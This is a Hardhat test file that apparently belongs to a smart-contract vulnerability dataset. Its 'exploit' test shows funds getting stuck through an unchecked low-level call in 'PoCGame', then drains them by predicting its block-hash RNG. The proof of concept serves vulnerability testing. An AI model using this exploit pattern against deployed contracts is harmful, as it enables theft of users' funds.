const fs = require("fs");
const path = require("path");
const { expect } = require("chai");
const { ethers, network } = require("hardhat");

describe("PoCGame unchecked_low_level_calls", function () {
  const ARTIFACT = path.join(
    __dirname,
    "../../artifacts/contracts/dataset/unchecked_low_level_calls/0x7d09edb07d23acb532a82be3da5c17d9d85806b4.sol/PoCGame.json"
  );

  function gameFactory() {
    const json = JSON.parse(fs.readFileSync(ARTIFACT));
    return ethers.getContractFactory(json.abi, json.bytecode);
  }

  it("functional check", async function () {
    const [owner, user, whale] = await ethers.getSigners();
    const betLimit = ethers.parseEther("0.01");

    const F = await gameFactory();
    // whale is a normal EOA that accepts the low-level call -> works on
    // vulnerable AND fixed versions.
    const game = await F.connect(owner).deploy(whale.address, betLimit);
    await game.waitForDeployment();
    const gameAddr = await game.getAddress();

    // Strictly required for the game to work at all.
    await (await game.connect(owner).OpenToThePublic()).wait();
    await (await game.connect(owner).AdjustDifficulty(2)).wait();

    const before = await ethers.provider.getBalance(gameAddr);
    await (await game.connect(user).wager({ value: betLimit })).wait();

    expect((await ethers.provider.getBalance(gameAddr)) - before).to.equal(betLimit);
    expect(await game.hasPlayerWagered(user.address)).to.equal(true);

    // need a later block than the wager block
    await network.provider.send("evm_mine");

    await expect(game.connect(user).play()).to.not.be.reverted;

    // wager resolved
    expect(await game.hasPlayerWagered(user.address)).to.equal(false);
  });

  it("exploit", async function () {
    const [owner, attacker, victim] = await ethers.getSigners();
    const betLimit = ethers.parseEther("0.01");
    const donation = ethers.parseEther("5");

    // Deploy the malicious whale (rejects transfers).
    const AttF = await ethers.getContractFactory(
      "contracts/llm/0x7d09edb07d23acb532a82be3da5c17d9d85806b4_attack.sol:Attacker"
    );
    const whale = await AttF.connect(owner).deploy();
    await whale.waitForDeployment();
    const whaleAddr = await whale.getAddress();

    const F = await gameFactory();
    const game = await F.connect(owner).deploy(whaleAddr, betLimit);
    await game.waitForDeployment();
    const gameAddr = await game.getAddress();

    await (await game.connect(owner).OpenToThePublic()).wait();
    await (await game.connect(owner).AdjustDifficulty(2)).wait();

    // Victim donates. On the VULNERABLE contract the low-level call to the
    // reverting whale fails silently, so the ether is stuck inside the game
    // (victim loses funds). On a FIXED contract this call is checked and the
    // whole donate() reverts, so this line throws and the test fails.
    await (await game.connect(victim).donate({ value: donation })).wait();

    // The stuck donation is now part of the pot.
    expect(await ethers.provider.getBalance(gameAddr)).to.be.greaterThanOrEqual(donation);

    const difficulty = 2n;
    const beforeAttacker = await ethers.provider.getBalance(attacker.address);

    // Attacker (an EOA, required by onlyRealPeople) wagers repeatedly until the
    // deterministic-per-block RNG yields a winning wager, then plays to drain
    // half of the pot (which includes the victim's stuck funds).
    let won = false;
    for (let i = 0; i < 80 && !won; i++) {
      const rc = await (await game.connect(attacker).wager({ value: betLimit })).wait();
      const wagerBlock = rc.blockNumber;
      await network.provider.send("evm_mine");

      const blk = await ethers.provider.getBlock(wagerBlock);
      const h = ethers.solidityPackedKeccak256(["bytes32", "address"], [blk.hash, attacker.address]);
      const winningNumber = (BigInt(h) % difficulty) + 1n;
      if (winningNumber === difficulty / 2n) {
        won = true;
      }
    }
    expect(won).to.equal(true);

    await (await game.connect(attacker).play()).wait();

    const afterAttacker = await ethers.provider.getBalance(attacker.address);

    // Attacker ends up with MORE ether than it started with (it extracted the
    // victim's stuck donation from the pot). This only holds on the vulnerable
    // contract.
    expect(afterAttacker).to.be.greaterThan(beforeAttacker);
  });
});
